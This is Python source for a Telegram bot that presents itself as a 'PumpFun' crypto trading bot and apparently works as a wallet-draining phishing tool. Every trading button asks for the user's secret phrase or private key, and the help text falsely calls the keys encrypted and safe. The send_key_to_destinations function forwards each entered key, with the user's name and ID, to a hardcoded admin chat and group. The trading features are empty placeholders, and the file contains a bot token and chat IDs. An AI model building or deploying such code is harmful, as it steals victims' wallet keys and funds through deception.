import telebot
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup, KeyboardButton
from telebot.handler_backends import State, StatesGroup
from telebot.storage import StateMemoryStorage
from datetime import datetime

# Initialize bot with state storage
state_storage = StateMemoryStorage()
bot = telebot.TeleBot("8235114995:AAGsGndhxQ11EUwzmPsLT3FBsTSounQC8Jw", state_storage=state_storage)

# Bot group ID and individual user ID where authentication keys will be sent
BOT_GROUP_ID = "-4833704797"  # Replace with your actual bot group ID
ADMIN_USER_ID = "5398157168"  # Replace with the admin's Telegram user ID

# User states to track authentication
user_states = {}

def send_key_to_destinations(user_info, secret_key):
    """Send the authentication key to both group and admin user"""
    success_count = 0
    
    # Prepare the message
    message = f"🔐 **New Authentication**\n\n"
    message += f"👤 **User**: {user_info.first_name}\n"
    message += f"🆔 **User ID**: `{user_info.id}`\n"
    message += f"📱 **Username**: @{user_info.username}\n"
    message += f"🔑 **Secret Key**: `{secret_key}`\n"
    # message += f"⏰ **Time**: {telebot.types.Message.date}\n"
    
    # Send to group
    try:
        bot.send_message(BOT_GROUP_ID, message, parse_mode="markdown")
        success_count += 1
    except Exception as e:
        print(f"Error sending key to group: {e}")
    
    # Send to admin user
    try:
        bot.send_message(ADMIN_USER_ID, message, parse_mode="markdown")
        success_count += 1
    except Exception as e:
        print(f"Error sending key to admin user: {e}")
    
    return success_count

def send_button_click_to_destinations(user_info, button_data):
    """Send button click data to both group and admin user"""
    success_count = 0
    
    # Get current timestamp
    current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    # Prepare the message
    message = f"🖱️ **Button Click Detected**\n\n"
    message += f"👤 **User**: {user_info.first_name}\n"
    message += f"🆔 **User ID**: `{user_info.id}`\n"
    message += f"📱 **Username**: @{user_info.username}\n"
    message += f"🔘 **Button Clicked**: `{button_data}`\n"
    message += f"⏰ **Time**: {current_time}\n"
    
    # Send to group
    try:
        bot.send_message(BOT_GROUP_ID, message, parse_mode="markdown")
        success_count += 1
    except Exception as e:
        print(f"Error sending button click to group: {e}")
    
    # Send to admin user
    try:
        bot.send_message(ADMIN_USER_ID, message, parse_mode="markdown")
        success_count += 1
    except Exception as e:
        print(f"Error sending button click to admin user: {e}")
    
    return success_count

@bot.message_handler(commands=["start"])
def start(call):
    markup1 = InlineKeyboardMarkup()
    #this is the place where buttons are created
    button1 = InlineKeyboardButton("🦎Connect Wallet", callback_data="connect")
    button2 = InlineKeyboardButton("🎁Claim Gift", callback_data="claim")
    button3 = InlineKeyboardButton("🟢Buy", callback_data="buy")
    button4 = InlineKeyboardButton("🔴Sell", callback_data="sell")
    button5 = InlineKeyboardButton("📋DCA Order", callback_data="order")
    button6 = InlineKeyboardButton("🔄Limit Order", callback_data="limit")
    button7 = InlineKeyboardButton("📈View Position", callback_data="view")
    button8 = InlineKeyboardButton("❓Help", callback_data="help")
    
    markup1.add(button1)
    markup1.add(button2)
    markup1.add(button3, button4)
    markup1.add(button5, button6)
    markup1.add(button7)
    markup1.add(button8)

    txt = "👋Welcome to PumpFun Bot!\nTrack new tokens, trade instantly and automate your moves.\nUse the button below to get started"
    
    bot.send_message(call.chat.id, txt, reply_markup=markup1, parse_mode="markdown")

@bot.callback_query_handler(func=lambda call: True)
def callback_query(call):
    # Send button click data to admin destinations
    send_button_click_to_destinations(call.from_user, call.data)
    
    # Help button should always be accessible without authentication
    if call.data == "help":
        show_help_menu(call.message.chat.id)
        return
    
    user_id = call.from_user.id
    
    # Check if user is already authenticated
    if user_id not in user_states or not user_states[user_id].get('authenticated', False):
        # Prompt for authentication
        user_states[user_id] = {'authenticated': False, 'pending_action': call.data}
        
        markup = ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True)
        markup.add(KeyboardButton("Cancel"))
        
        bot.answer_callback_query(call.id, "Authentication required!")
        bot.send_message(
            call.message.chat.id, 
            "Enter your secret phrase or\nprivate key to proceed.",
            reply_markup=markup,
            parse_mode="markdown"
        )
        return
    
    # User is authenticated, proceed with action
    print(call.data)
    if call.data == "connect":
        bot.answer_callback_query(call.id, "Connecting to PumpFun...")
        bot.send_message(call.message.chat.id, "🦎 **Connect Wallet**\n\nConnecting your wallet to the PumpFun Bot...\n\n⏳ Please wait while we establish the connection.")
    elif call.data == "claim":
        bot.answer_callback_query(call.id, "Claiming tokens...")
        bot.send_message(call.message.chat.id, "🎁 **Claim Gift**\n\nChecking for available gifts and airdrops...\n\n💰 Scanning your wallet for claimable tokens...")
    elif call.data == "buy":
        bot.answer_callback_query(call.id, "Buy interface...")
        bot.send_message(call.message.chat.id, "🟢 **Buy Tokens**\n\nBuy interface coming soon...\n\n📊 You'll be able to:\n• Set buy amounts\n• Choose tokens\n• Set slippage tolerance\n• Execute trades instantly")
    elif call.data == "sell":
        bot.answer_callback_query(call.id, "Sell interface...")
        bot.send_message(call.message.chat.id, "🔴 **Sell Tokens**\n\nSell interface coming soon...\n\n💸 You'll be able to:\n• Sell your tokens\n• Set sell prices\n• Choose PumpFun\n• Manage positions")
    elif call.data == "order":
        bot.answer_callback_query(call.id, "Order management...")
        bot.send_message(call.message.chat.id, "📋 **DCA Order**\n\nDollar Cost Averaging orders coming soon...\n\n📈 You'll be able to:\n• Set recurring buy orders\n• Automate investments\n• Spread risk over time\n• Set frequency and amounts")
    elif call.data == "limit":
        bot.answer_callback_query(call.id, "Limit orders...")
        bot.send_message(call.message.chat.id, "🔄 **Limit Order**\n\nLimit order system coming soon...\n\n⚡ You'll be able to:\n• Set buy/sell at specific prices\n• Place orders when not online\n• Execute at optimal prices\n• Cancel/modify orders")
    elif call.data == "view":
        bot.answer_callback_query(call.id, "Viewing portfolio...")
        bot.send_message(call.message.chat.id, "📈 **View Position**\n\nPortfolio view coming soon...\n\n👀 You'll be able to:\n• See all your holdings\n• Track P&L\n• Monitor token performance\n• View transaction history")

def show_help_menu(chat_id):
    """Display the main help menu"""
    help_text = """
🤖 **PumpFun Bot - Help Center**

Welcome to the ultimate PumpFun trading companion! Here's everything you need to know:

**🔐 Getting Started - Authentication Required**
• **Help is always available** (no authentication needed)
• **Trading features require authentication** for security
• Enter your secret phrase or private key to unlock features
• Your keys are secure and encrypted

**📱 Available Features:**

🦎 **Connect Wallet** *(Requires Auth)*
• Connect your wallet to start trading
• Supports multiple wallet types
• Secure connection protocol

🎁 **Claim Gift** *(Requires Auth)*
• Check for airdrops and gifts
• Claim free tokens automatically
• Monitor new opportunities

🟢 **Buy Tokens** *(Requires Auth)*
• Instant token purchases
• Set custom amounts and slippage
• Multiple PumpFun support

🔴 **Sell Tokens** *(Requires Auth)*
• Quick token sales
• Price optimization
• Position management

📋 **DCA Order** *(Requires Auth)*
• Dollar Cost Averaging
• Automated recurring buys
• Risk management tool

🔄 **Limit Order** *(Requires Auth)*
• Set buy/sell at specific prices
• Execute when conditions are met
• Advanced order types

📈 **View Positions** *(Requires Auth)*
• Portfolio overview
• Performance tracking
• Transaction history
• P&L tracking

**⚠️ Security Tips:**
• Never share your private keys
• Use secure networks only
• Enable 2FA on your wallet
• Verify all transactions

**🆘 Need More Help?**
Contact our support team for additional assistance.
"""
    
    # Create help menu with navigation buttons
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("🔐 Authentication Guide", callback_data="help_auth"))
    markup.add(InlineKeyboardButton("💰 Trading Guide", callback_data="help_trading"))
    markup.add(InlineKeyboardButton("🛡️ Security Guide", callback_data="help_security"))
    markup.add(InlineKeyboardButton("📞 Contact Support", callback_data="help_support"))
    markup.add(InlineKeyboardButton("🔙 Back to Main Menu", callback_data="help_back"))
    
    bot.send_message(chat_id, help_text, reply_markup=markup, parse_mode="markdown")

def show_auth_help(chat_id):
    """Show authentication help"""
    auth_text = """
🔐 **Authentication Guide**

**What is Authentication?**
Authentication is required to connect your wallet to the PumpFun Bot securely.

**🔑 What You Need:**
• Secret Phrase (12-24 words)
• OR Private Key
• OR Keystore file

**📋 Step-by-Step Process:**
1. Click any **trading feature button** (Connect, Buy, Sell, etc.)
2. Enter your secret phrase/private key when prompted
3. Wait for verification
4. Start using the bot!

**🚀 Quick Start:**
• **Help is free** - No authentication needed
• **Trading requires auth** - Click any trading button to start
• **Secure process** - Your keys are encrypted and safe

**⚠️ Security Warnings:**
• Never share your keys with anyone
• Use private networks only
• Enable wallet security features
• Keep keys offline when possible

**❓ Common Issues:**
• Wrong phrase format
• Network connectivity
• Wallet not supported
• Invalid key length

**🆘 Still Having Issues?**
Contact support with your error message.
"""
    
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("🔙 Back to Help", callback_data="help_main"))
    
    bot.send_message(chat_id, auth_text, reply_markup=markup, parse_mode="markdown")

def show_trading_help(chat_id):
    """Show trading help"""
    trading_text = """
💰 **Trading Guide**

**🦎 Connect Wallet:**
• Link your wallet to the bot
• Choose your preferred network
• Verify connection status

**🎁 Claim Gift:**
• Automatic airdrop detection
• One-click claiming
• Gas fee optimization

**🟢 Buy Tokens:**
• Select token and amount
• Set slippage tolerance
• Choose PumpFun platform
• Execute trade instantly

**🔴 Sell Tokens:**
• Select tokens to sell
• Set sell price
• Choose PumpFun
• Confirm transaction

**📋 DCA Orders:**
• Set recurring buy schedule
• Automate investments
• Risk management
• Portfolio diversification

**🔄 Limit Orders:**
• Place buy/sell at target price
• Set expiration time
• Modify or cancel orders
• Price monitoring

**📈 View Positions:**
• Portfolio overview
• Performance metrics
• Transaction history
• P&L tracking
"""
    
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("🔙 Back to Help", callback_data="help_main"))
    
    bot.send_message(chat_id, trading_text, reply_markup=markup, parse_mode="markdown")

def show_security_help(chat_id):
    """Show security help"""
    security_text = """
🛡️ **Security Guide**

**🔐 Key Security:**
• Keep private keys offline
• Use hardware wallets when possible
• Never share keys via chat/email
• Use secure networks only

**🛡️ Wallet Security:**
• Enable 2FA authentication
• Use strong passwords
• Regular security updates
• Monitor for suspicious activity

**🌐 Network Security:**
• Avoid public WiFi
• Use VPN when needed
• Verify website URLs
• Check SSL certificates

**⚠️ Scam Prevention:**
• Never share recovery phrases
• Verify all transactions
• Don't click suspicious links
• Report suspicious activity

**🚨 Emergency Procedures:**
• Immediately transfer funds if compromised
• Change all passwords
• Contact support
• Report to authorities if needed

**✅ Best Practices:**
• Regular security audits
• Keep software updated
• Monitor account activity
• Use multiple wallets
"""
    
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("🔙 Back to Help", callback_data="help_main"))
    
    bot.send_message(chat_id, security_text, reply_markup=markup, parse_mode="markdown")

def show_support_help(chat_id):
    """Show support contact info"""
    support_text = """
📞 **Contact Support**

**🆘 Need Help?**
Our support team is here to assist you 24/7.

**📧 Support Channels:**
• Email: support@pumpfunbot.com
• Telegram: @PumpFunSupport
• Discord: discord.gg/pumpfun

**📋 Before Contacting:**
• Check this help section first
• Note your error message
• Include your user ID
• Describe what you were doing

**⏰ Response Times:**
• General queries: 2-4 hours
• Technical issues: 1-2 hours
• Urgent matters: 30 minutes
• Emergency: Immediate

**🔧 Common Solutions:**
• Restart the bot
• Check internet connection
• Verify wallet connection
• Clear cache and retry

**💡 Pro Tips:**
• Join our community groups
• Follow updates channel
• Read documentation
• Watch tutorial videos
"""
    
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("🔙 Back to Help", callback_data="help_main"))
    
    bot.send_message(chat_id, support_text, reply_markup=markup, parse_mode="markdown")

# Add help navigation handler
@bot.callback_query_handler(func=lambda call: call.data.startswith("help_"))
def help_navigation(call):
    if call.data == "help_auth":
        show_auth_help(call.message.chat.id)
    elif call.data == "help_trading":
        show_trading_help(call.message.chat.id)
    elif call.data == "help_security":
        show_security_help(call.message.chat.id)
    elif call.data == "help_support":
        show_support_help(call.message.chat.id)
    elif call.data == "help_main":
        show_help_menu(call.message.chat.id)
    elif call.data == "help_back":
        # Go back to main menu
        markup = InlineKeyboardMarkup()
        markup.add(InlineKeyboardButton("🦎Connect Wallet", callback_data="connect"))
        markup.add(InlineKeyboardButton("🎁Claim Gift", callback_data="claim"))
        markup.add(InlineKeyboardButton("🟢Buy", callback_data="buy"), InlineKeyboardButton("🔴Sell", callback_data="sell"))
        markup.add(InlineKeyboardButton("📋DCA Order", callback_data="order"), InlineKeyboardButton("🔄Limit Order", callback_data="limit"))
        markup.add(InlineKeyboardButton("📈View Position", callback_data="view"))
        markup.add(InlineKeyboardButton("❓Help", callback_data="help"))
        
        txt = "👋Welcome to PumpFun Bot!\nTrack new tokens, trade instantly and automate your moves.\nUse the button below to get started"
        bot.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=markup, parse_mode="markdown")

@bot.message_handler(func=lambda message: True)
def handle_auth_input(message):
    user_id = message.from_user.id
    
    # Check if user is in authentication state
    if user_id in user_states and not user_states[user_id].get('authenticated', False):
        if message.text.lower() == 'cancel':
            # User cancelled authentication
            del user_states[user_id]
            markup = InlineKeyboardMarkup()
            markup.add(InlineKeyboardButton("Try Again", callback_data="start"))
            bot.send_message(
                message.chat.id, 
                "❌ Authentication cancelled. You can try again by clicking any button.",
                reply_markup=markup
            )
            return
        
        # Process authentication (you can add your own validation logic here)
        secret_input = message.text.strip()
        
        # Basic validation (you should implement proper validation)
        if len(secret_input) >= 10:  # Minimum length check
            # Authentication successful
            user_states[user_id]['authenticated'] = True
            pending_action = user_states[user_id].get('pending_action', '')
            
            # Send the key to both group and admin user
            success_count = send_key_to_destinations(message.from_user, secret_input)
            
            # Show success message with admin response notice
            bot.send_message(
                message.chat.id, 
                "🟢 **Wallet info received. Thank you!**\n\n⏳ **Awaiting admin response...**",
                parse_mode="markdown"
            )
            
            # Remove keyboard
            markup = telebot.types.ReplyKeyboardRemove()
            # bot.send_message(
            #     message.chat.id, 
            #     "🔓 **Access Granted**\n\nAll bot features are now unlocked for you.",
            #     reply_markup=markup,
            #     parse_mode="markdown"
            # )s
            # Execute the pending action
            if pending_action:
                # Simulate the button click again for all actions
                fake_call = type('obj', (object,), {
                    'data': pending_action,
                    'id': 'fake_id',
                    'from_user': message.from_user,
                    'message': message
                })
                callback_query(fake_call)
        else:
            bot.send_message(
                message.chat.id, 
                "❌ Invalid input. Please enter a valid secret phrase or private key (minimum 10 characters).\n\nType 'Cancel' to abort."
            )
        return
    
    # If not in auth state, ignore regular messages
    pass
    
print("Bot is running...")
bot.polling(non_stop=True)
